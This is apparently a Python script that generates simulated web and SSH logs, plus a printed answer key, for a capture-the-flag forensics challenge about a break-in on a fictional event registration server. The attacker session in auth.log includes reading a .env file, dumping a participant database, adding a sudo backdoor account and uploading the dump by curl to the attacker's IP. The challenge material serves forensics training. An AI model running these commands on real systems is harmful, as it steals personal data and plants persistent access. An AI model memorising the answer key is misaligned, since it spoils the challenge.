#!/usr/bin/env python3
"""
Build the "After Hours" forensics challenge (Cyberfest CTF, FOR-03).

Generates two logs from a fictional Cyberfest registration server
(register.cyberfest.test), covering about 26 hours around the break-in night:

  access.log  Apache/Nginx combined format, normal visitors + crawler + scanners + attacker
  auth.log    syslog format, SSH logins, sudo, cron, internet brute force + attacker

The attacker (203.0.113.66) scans the site at about 02:07, downloads
/backup/config.php.bak at 02:11, logs in over SSH as "organiser" with that
password at 02:14, then reads secrets, dumps the participant table, creates a
backdoor account whose comment is base64("<prefix><flag>") and uploads the dump.

Noise inside the 02:00-03:00 window: night-owl visitors (including a few 404s),
an SSH brute-force burst from another IP, a scanner probing /wp-login.php etc.,
and the usual hourly cron sessions.

Usage:
  python3 make_after_hours.py --flag "CF26{th3_0rg4n1s3r_w4s_4sl33p}" --seed 1

Only the Python standard library is needed.
"""
import argparse
import base64
import datetime as dt
import os
import random
import sys
import zipfile
from pathlib import Path

HOST = "register.cyberfest.test"
ATTACKER = "203.0.113.66"
ORGANISER_IP = "198.51.100.10"
TZ = "+0800"

BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-A546E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Redmi Note 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
ATTACKER_UA = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
CRAWLER_UA = "Mozilla/5.0 (compatible; ExampleSearchBot/2.1; +http://bot.example.com/)"
SCANNER_UAS = ["Mozilla/5.0 zgrab/0.x", "python-requests/2.31.0", "Go-http-client/1.1"]

PAGES = {  # path: (status, size range)
    "/": (200, (6800, 7200)),
    "/schedule": (200, (5000, 5400)),
    "/speakers": (200, (6100, 6600)),
    "/faq": (200, (4200, 4500)),
    "/about": (200, (3600, 3900)),
    "/register": (200, (4800, 5100)),
    "/login": (200, (3100, 3300)),
    "/dashboard": (200, (5600, 6100)),
    "/register/success": (200, (2900, 3100)),
}
ASSETS = {
    "/static/css/main.css": (200, (18432, 18432)),
    "/static/js/app.js": (200, (40960, 40960)),
    "/static/img/logo.png": (200, (12288, 12288)),
    "/static/img/hero.jpg": (200, (184320, 184320)),
    "/favicon.ico": (200, (4286, 4286)),
}
SPEAKER_IMGS = [f"/static/img/speakers/{n}.jpg" for n in ("aisyah", "daniel", "mei-ling", "ravi", "farid")]
HARMLESS_404 = ["/favicon.png", "/apple-touch-icon.png", "/apple-touch-icon-precomposed.png",
                "/static/img/speakers/guest.jpg", "/schedule.pdf", "/register/"]
SCANNER_PATHS = ["/wp-login.php", "/xmlrpc.php", "/.env", "/wp-admin/", "/phpmyadmin/", "/.git/HEAD",
                 "/admin/", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/cgi-bin/luci",
                 "/backup/", "/config.json", "/server-status", "/actuator/health", "/.aws/credentials"]
ATTACKER_PATHS = ["/admin", "/admin.php", "/administrator/", "/.git/config", "/.git/HEAD", "/.env",
                  "/.env.bak", "/backup.zip", "/backup.tar.gz", "/db.sql", "/database.sql", "/dump.sql",
                  "/phpmyadmin/", "/pma/", "/server-status", "/config.php", "/config.php.bak", "/old/",
                  "/test/", "/dev/", "/staging/", "/api/", "/api/v1/users", "/uploads/", "/private/",
                  "/logs/", "/backup/backup.zip", "/backup/db.sql", "/backup/config.php",
                  "/backup/config.bak", "/backup/config.php.old", "/backup/site.tar.gz"]

# relative traffic by hour of day (0-23)
HOUR_WEIGHT = [6, 4, 3, 2, 1, 1, 2, 5, 10, 14, 16, 16, 15, 16, 17, 16, 15, 14, 16, 20, 22, 20, 15, 10]


def ts_access(t):
    return t.strftime("%d/%b/%Y:%H:%M:%S ") + TZ


def ts_syslog(t):
    return t.strftime("%b ") + f"{t.day:2d}" + t.strftime(" %H:%M:%S")


def access_line(ip, t, method, path, status, size, ref, ua):
    return (t, f'{ip} - - [{ts_access(t)}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"')


class Gen:
    def __init__(self, rng, start, end, night):
        self.rng = rng
        self.start, self.end, self.night = start, end, night
        self.acc = []
        self.auth = []
        self.pid = 1800

    def nextpid(self, t=None):
        # PIDs grow with time, like a real system
        if t is None:
            return self.pid
        self.pid = 1800 + int((t - self.start).total_seconds() / 9) + self.rng.randint(0, 6)
        return self.pid

    def rand_time(self, a, b):
        return a + dt.timedelta(seconds=self.rng.uniform(0, (b - a).total_seconds()))

    def weighted_time(self):
        while True:
            t = self.rand_time(self.start, self.end)
            if self.rng.random() * max(HOUR_WEIGHT) < HOUR_WEIGHT[t.hour]:
                return t

    # ---------- access.log ----------
    def visitor_ip(self):
        if self.rng.random() < 0.7:
            return f"198.51.100.{self.rng.randint(11, 254)}"
        return f"192.0.2.{self.rng.randint(2, 254)}"

    def visit(self, t, ip=None, ua=None, allow_404=True):
        r = self.rng
        ip = ip or self.visitor_ip()
        ua = ua or r.choice(BROWSER_UAS)
        ref = "-"
        flow = r.choice(["browse", "browse", "register", "register", "login", "quick"])
        pages = ["/"]
        if flow == "browse":
            pages += r.sample(["/schedule", "/speakers", "/faq", "/about"], r.randint(1, 3))
        elif flow == "register":
            pages += r.sample(["/schedule", "/speakers"], r.randint(0, 1)) + ["/register", "POST /register", "/register/success"]
        elif flow == "login":
            pages = ["/login", "POST /login", "/dashboard", "/api/slots"]
        first = True
        for p in pages:
            method = "GET"
            if p.startswith("POST "):
                method, p = "POST", p[5:]
                status, size = 302, r.randint(0, 0)
            elif p == "/api/slots":
                status, size = 200, r.randint(820, 900)
            else:
                status, size = PAGES[p][0], r.randint(*PAGES[p][1])
            self.acc.append(access_line(ip, t, method, p, status, size, ref, ua))
            page_ref = f"https://{HOST}{p}"
            if method == "GET" and p != "/api/slots" and (first or r.random() < 0.15):
                for a, (st, sz) in ASSETS.items():
                    t += dt.timedelta(milliseconds=r.randint(40, 400))
                    self.acc.append(access_line(ip, t, "GET", a, st, sz[0], page_ref, ua))
                first = False
            if p == "/speakers":
                for img in r.sample(SPEAKER_IMGS, r.randint(2, 5)):
                    t += dt.timedelta(milliseconds=r.randint(40, 300))
                    self.acc.append(access_line(ip, t, "GET", img, 200, r.randint(30000, 90000), page_ref, ua))
            if allow_404 and r.random() < 0.08:
                t += dt.timedelta(milliseconds=r.randint(50, 500))
                self.acc.append(access_line(ip, t, "GET", r.choice(HARMLESS_404), 404, 162, page_ref, ua))
            ref = page_ref
            t += dt.timedelta(seconds=r.uniform(2, 45))
        return t

    def crawler(self):
        ip = "192.0.2.80"
        t = self.start + dt.timedelta(minutes=13)
        paths = list(PAGES) + list(ASSETS) + SPEAKER_IMGS + ["/robots.txt", "/sitemap.xml"]
        while t < self.end:
            p = self.rng.choice(paths)
            if p in ("/dashboard", "/register/success"):
                st, sz = 302, 0
            elif p in PAGES:
                st, sz = 200, self.rng.randint(*PAGES[p][1])
            elif p in ASSETS:
                st, sz = 200, ASSETS[p][1][0]
            elif p == "/robots.txt":
                st, sz = 200, 68
            elif p == "/sitemap.xml":
                st, sz = 200, 1210
            else:
                st, sz = 200, self.rng.randint(30000, 90000)
            self.acc.append(access_line(ip, t, "GET", p, st, sz, "-", CRAWLER_UA))
            t += dt.timedelta(seconds=self.rng.uniform(20, 140))

    def web_scanner(self, ip, t, n):
        ua = self.rng.choice(SCANNER_UAS)
        for p in self.rng.sample(SCANNER_PATHS, n):
            st = 403 if p == "/backup/" else 404
            self.acc.append(access_line(ip, t, "GET", p, st, 199 if st == 403 else 162, "-", ua))
            t += dt.timedelta(seconds=self.rng.uniform(0.2, 2.5))

    def attacker_web(self):
        r = self.rng
        t = self.night.replace(hour=2, minute=6, second=51)
        self.acc.append(access_line(ATTACKER, t, "GET", "/", 200, r.randint(*PAGES["/"][1]), "-", ATTACKER_UA))
        t += dt.timedelta(seconds=4)
        self.acc.append(access_line(ATTACKER, t, "GET", "/robots.txt", 200, 68, "-", ATTACKER_UA))
        t = self.night.replace(hour=2, minute=7, second=2)
        for p in ATTACKER_PATHS:
            st = 404
            if p in ("/phpmyadmin/", "/pma/"):
                st = 404
            if p in ("/uploads/", "/logs/", "/private/"):
                st = 403
            self.acc.append(access_line(ATTACKER, t, "GET", p, st, 199 if st == 403 else 162, "-", ATTACKER_UA))
            t += dt.timedelta(seconds=r.uniform(0.3, 1.2))
        t = self.night.replace(hour=2, minute=9, second=30)
        self.acc.append(access_line(ATTACKER, t, "GET", "/backup/", 403, 199, "-", ATTACKER_UA))
        t += dt.timedelta(seconds=40)
        for p in ["/backup/index.php", "/backup/config.php.orig", "/backup/config.php~",
                  "/backup/config.php.save", "/backup/.config.php.swp"]:
            self.acc.append(access_line(ATTACKER, t, "GET", p, 404, 162, "-", ATTACKER_UA))
            t += dt.timedelta(seconds=r.uniform(8, 20))
        t = self.night.replace(hour=2, minute=11, second=45)
        self.acc.append(access_line(ATTACKER, t, "GET", "/backup/config.php.bak", 200, 1408, "-", ATTACKER_UA))

    # ---------- auth.log ----------
    def a(self, t, text):
        self.auth.append((t, f"{ts_syslog(t)} register {text}"))

    def cron(self):
        t = self.start.replace(minute=17, second=1) + dt.timedelta(hours=1)
        while t < self.end:
            pid = self.nextpid(t)
            self.a(t, f"CRON[{pid}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
            self.a(t + dt.timedelta(seconds=self.rng.randint(0, 1)), f"CRON[{pid}]: pam_unix(cron:session): session closed for user root")
            t += dt.timedelta(hours=1)

    def ssh_bruteforce(self, ip, t, n):
        r = self.rng
        users = ["root", "admin", "ubuntu", "test", "user", "oracle", "postgres", "git", "pi", "deploy", "ftpuser", "guest"]
        for _ in range(n):
            pid = self.nextpid(t)
            port = r.randint(30000, 65000)
            u = r.choice(users)
            if u == "root":
                self.a(t, f"sshd[{pid}]: Failed password for root from {ip} port {port} ssh2")
                t += dt.timedelta(seconds=r.uniform(1, 3))
                self.a(t, f"sshd[{pid}]: Connection closed by authenticating user root {ip} port {port} [preauth]")
            else:
                self.a(t, f"sshd[{pid}]: Invalid user {u} from {ip} port {port}")
                t += dt.timedelta(seconds=r.uniform(0.5, 2))
                self.a(t, f"sshd[{pid}]: Failed password for invalid user {u} from {ip} port {port} ssh2")
                t += dt.timedelta(seconds=r.uniform(1, 3))
                self.a(t, f"sshd[{pid}]: Connection closed by invalid user {u} {ip} port {port} [preauth]")
            t += dt.timedelta(seconds=r.uniform(2, 9))

    def ssh_probe(self, ip, t):
        pid = self.nextpid(t)
        self.a(t, f"sshd[{pid}]: Connection closed by {ip} port {self.rng.randint(30000, 65000)} [preauth]")

    def session(self, t, ip, method, port, tty, sess_no, cmds, logout_after):
        pid = self.nextpid(t)
        self.a(t, f"sshd[{pid}]: Accepted {method} for organiser from {ip} port {port} ssh2")
        self.a(t, f"sshd[{pid}]: pam_unix(sshd:session): session opened for user organiser(uid=1000) by (uid=0)")
        self.a(t + dt.timedelta(milliseconds=200), f"systemd-logind[612]: New session {sess_no} of user organiser.")
        for (when, pwd, cmd, extra) in cmds:
            cmd_pid = str(self.nextpid(when + dt.timedelta(milliseconds=300)))
            extra = [e.replace("{PID}", cmd_pid) for e in extra]
            self.a(when, f"sudo: organiser : TTY={tty} ; PWD={pwd} ; USER=root ; COMMAND={cmd}")
            self.a(when, "sudo: pam_unix(sudo:session): session opened for user root(uid=0) by organiser(uid=1000)")
            for e in extra:
                self.a(when + dt.timedelta(milliseconds=300), e)
            self.a(when + dt.timedelta(seconds=self.rng.randint(1, 4)), "sudo: pam_unix(sudo:session): session closed for user root")
        end = logout_after
        self.a(end, f"sshd[{pid}]: Received disconnect from {ip} port {port}:11: disconnected by user")
        self.a(end, f"sshd[{pid}]: Disconnected from user organiser {ip} port {port}")
        self.a(end, f"sshd[{pid}]: pam_unix(sshd:session): session closed for user organiser")
        self.a(end + dt.timedelta(milliseconds=100), f"systemd-logind[612]: Session {sess_no} logged out. Waiting for processes to exit.")
        self.a(end + dt.timedelta(milliseconds=200), f"systemd-logind[612]: Removed session {sess_no}.")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--flag", required=True, help='full flag, e.g. "CF26{th3_0rg4n1s3r_w4s_4sl33p}"')
    ap.add_argument("--prefix", default="backup account - ", help="text placed before the flag before encoding")
    ap.add_argument("--date", default="2027-01-16", help="date of the break-in night, YYYY-MM-DD (default 2027-01-16)")
    ap.add_argument("--visits", type=int, default=1300, help="number of normal visitor sessions (default 1300)")
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("--out", default="build")
    ap.add_argument("--zip", default="after_hours.zip")
    args = ap.parse_args()

    rng = random.Random(args.seed)
    night = dt.datetime.strptime(args.date, "%Y-%m-%d")
    start = night - dt.timedelta(hours=17)          # 07:00 the day before
    end = night + dt.timedelta(hours=9, minutes=30)  # 09:30 on the day
    g = Gen(rng, start, end, night)
    w = lambda h, m, s=0: night.replace(hour=h, minute=m, second=s)

    payload = base64.b64encode((args.prefix + args.flag).encode()).decode()

    # ---- access.log ----
    for _ in range(args.visits):
        g.visit(g.weighted_time())
    # night owls inside the window, some with harmless 404s
    for m in (2, 9, 15, 24, 31, 38, 44, 52, 57):
        g.visit(w(2, m, rng.randint(0, 59)))
    g.acc.append(access_line("198.51.100.147", w(2, 33, 12), "GET", "/schedule.pdf", 404, 162,
                             f"https://{HOST}/schedule", BROWSER_UAS[2]))
    g.acc.append(access_line("198.51.100.147", w(2, 33, 15), "GET", "/static/img/speakers/guest.jpg", 404, 162,
                             f"https://{HOST}/speakers", BROWSER_UAS[2]))
    g.crawler()
    # internet web scanners: daytime ones plus one at 02:41
    for (ip, t, n) in [("192.0.2.211", start + dt.timedelta(hours=4, minutes=12), 9),
                       ("192.0.2.37", start + dt.timedelta(hours=9, minutes=48), 11),
                       ("192.0.2.164", start + dt.timedelta(hours=13, minutes=5), 7),
                       ("192.0.2.99", w(2, 41, 7), 8),
                       ("192.0.2.58", w(6, 22, 40), 10)]:
        g.web_scanner(ip, t, n)
    g.attacker_web()

    # ---- auth.log ----
    g.cron()
    for (ip, t, n) in [("192.0.2.14", start + dt.timedelta(hours=2, minutes=31), 40),
                       ("192.0.2.233", start + dt.timedelta(hours=7, minutes=2), 25),
                       ("192.0.2.71", start + dt.timedelta(hours=11, minutes=44), 60),
                       ("192.0.2.188", start + dt.timedelta(hours=15, minutes=20), 18),
                       ("192.0.2.45", w(2, 33, 20), 22),      # brute force inside the window
                       ("192.0.2.120", w(5, 10, 3), 30)]:
        g.ssh_bruteforce(ip, t, n)
    for _ in range(25):
        g.ssh_probe(f"192.0.2.{rng.randint(2, 254)}", g.weighted_time())
    g.ssh_probe("192.0.2.19", w(2, 48, 31))

    # real organiser: daytime key logins
    d = start  # the day before
    g.session(d.replace(hour=10, minute=12, second=44), ORGANISER_IP, "publickey", 50114, "pts/0", 41, [
        (d.replace(hour=10, minute=13, second=20), "/home/organiser", "/usr/bin/systemctl status nginx", []),
        (d.replace(hour=10, minute=15, second=2), "/home/organiser", "/usr/bin/tail -n 50 /var/log/nginx/error.log", []),
        (d.replace(hour=10, minute=19, second=48), "/var/www/register", "/usr/bin/systemctl reload nginx", []),
    ], d.replace(hour=10, minute=24, second=10))
    g.session(d.replace(hour=16, minute=40, second=5), ORGANISER_IP, "publickey", 52260, "pts/0", 44, [
        (d.replace(hour=16, minute=41, second=33), "/var/www/register",
         "/usr/bin/bash -c echo eyJldmVudCI6ICJDeWJlcmZlc3QgMjAyNiIsICJzbG90cyI6IDIwMCwgIm9wZW4iOiB0cnVlfQ== | base64 -d > /var/www/register/config/event.json", []),
        (d.replace(hour=16, minute=42, second=10), "/var/www/register", "/usr/bin/chown www-data:www-data /var/www/register/config/event.json", []),
        (d.replace(hour=16, minute=45, second=51), "/var/www/register",
         "/usr/bin/mkdir -p /var/www/register/public/backup", []),
        (d.replace(hour=16, minute=46, second=19), "/var/www/register",
         "/usr/bin/cp config.php /var/www/register/public/backup/config.php.bak", []),
        (d.replace(hour=16, minute=52, second=7), "/home/organiser", "/usr/bin/systemctl restart php8.2-fpm", []),
    ], d.replace(hour=16, minute=58, second=40))
    g.session(d.replace(hour=22, minute=3, second=17), ORGANISER_IP, "publickey", 49821, "pts/0", 47, [
        (d.replace(hour=22, minute=4, second=2), "/home/organiser", "/usr/bin/certbot renew --dry-run", []),
    ], d.replace(hour=22, minute=7, second=55))

    # attacker session
    g.session(w(2, 14, 9), ATTACKER, "password", 51822, "pts/1", 52, [
        (w(2, 16, 30), "/home/organiser", "/usr/bin/cat /var/www/register/.env", []),
        (w(2, 18, 52), "/home/organiser", "/usr/bin/bash -c mysqldump cyberfest participants > /tmp/participants.sql", []),
        (w(2, 21, 7), "/tmp", f"/usr/sbin/useradd -c {payload} -m sysbackup",
         ["useradd[{PID}]: new group: name=sysbackup, GID=1002",
          "useradd[{PID}]: new user: name=sysbackup, UID=1002, GID=1002, home=/home/sysbackup, shell=/bin/sh, from=/dev/pts/1"]),
        (w(2, 21, 40), "/tmp", "/usr/sbin/usermod -aG sudo sysbackup",
         ["usermod[{PID}]: add 'sysbackup' to group 'sudo'",
          "usermod[{PID}]: add 'sysbackup' to shadow group 'sudo'"]),
        (w(2, 23, 40), "/tmp", f"/usr/bin/curl -T /tmp/participants.sql http://{ATTACKER}/up", []),
        (w(2, 24, 55), "/tmp", "/usr/bin/rm /tmp/participants.sql", []),
    ], w(2, 26, 12))

    # ---- write ----
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)
    g.acc.sort(key=lambda x: x[0])
    g.auth.sort(key=lambda x: x[0])
    acc_text = "\n".join(l for _, l in g.acc) + "\n"
    auth_text = "\n".join(l for _, l in g.auth) + "\n"
    (out / "access.log").write_text(acc_text)
    (out / "auth.log").write_text(auth_text)

    zip_path = out / args.zip
    date_tuple = (end.year, end.month, end.day, end.hour, end.minute, 0)
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
        for name, text in (("after_hours/access.log", acc_text), ("after_hours/auth.log", auth_text)):
            zi = zipfile.ZipInfo(name, date_time=date_tuple)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = 0o100644 << 16
            z.writestr(zi, text)

    # ---- checks ----
    both = acc_text + auth_text
    print("Checks")
    print(f"  access.log lines: {len(g.acc)}, auth.log lines: {len(g.auth)}")
    for needle in (args.flag, args.flag[:5], base64.b64encode(args.flag[:4].encode()).decode()[:4]):
        print(f"  '{needle}' appears in logs: {needle in both}")
    counts = {}
    for _, l in g.acc:
        ip = l.split(" ", 1)[0]
        counts[ip] = counts.get(ip, 0) + 1
    top = sorted(counts.items(), key=lambda x: -x[1])[:5]
    rank = sorted(counts.values(), reverse=True).index(counts[ATTACKER]) + 1
    print(f"  Top IPs by requests: {top}")
    print(f"  Attacker rank by request count: #{rank} of {len(counts)}")
    win_acc = sum(1 for t, _ in g.acc if t.date() == night.date() and t.hour == 2)
    win_auth = sum(1 for t, _ in g.auth if t.date() == night.date() and t.hour == 2)
    print(f"  Lines in 02:00-03:00 window: access {win_acc}, auth {win_auth}")
    print(f"  Zip: {zip_path} ({zip_path.stat().st_size/1024:.0f} KB)")
    print("\nAnswer key (keep private)")
    print(f"  Attacker IP: {ATTACKER}")
    print("  Entry: GET /backup/config.php.bak (02:11:45), then SSH password login as organiser (02:14:09)")
    print("  Backdoor account: sysbackup (02:21:07)")
    print(f"  Encoded comment: {payload}")
    print(f"  Decodes to: {args.prefix}{args.flag}")


if __name__ == "__main__":
    main()
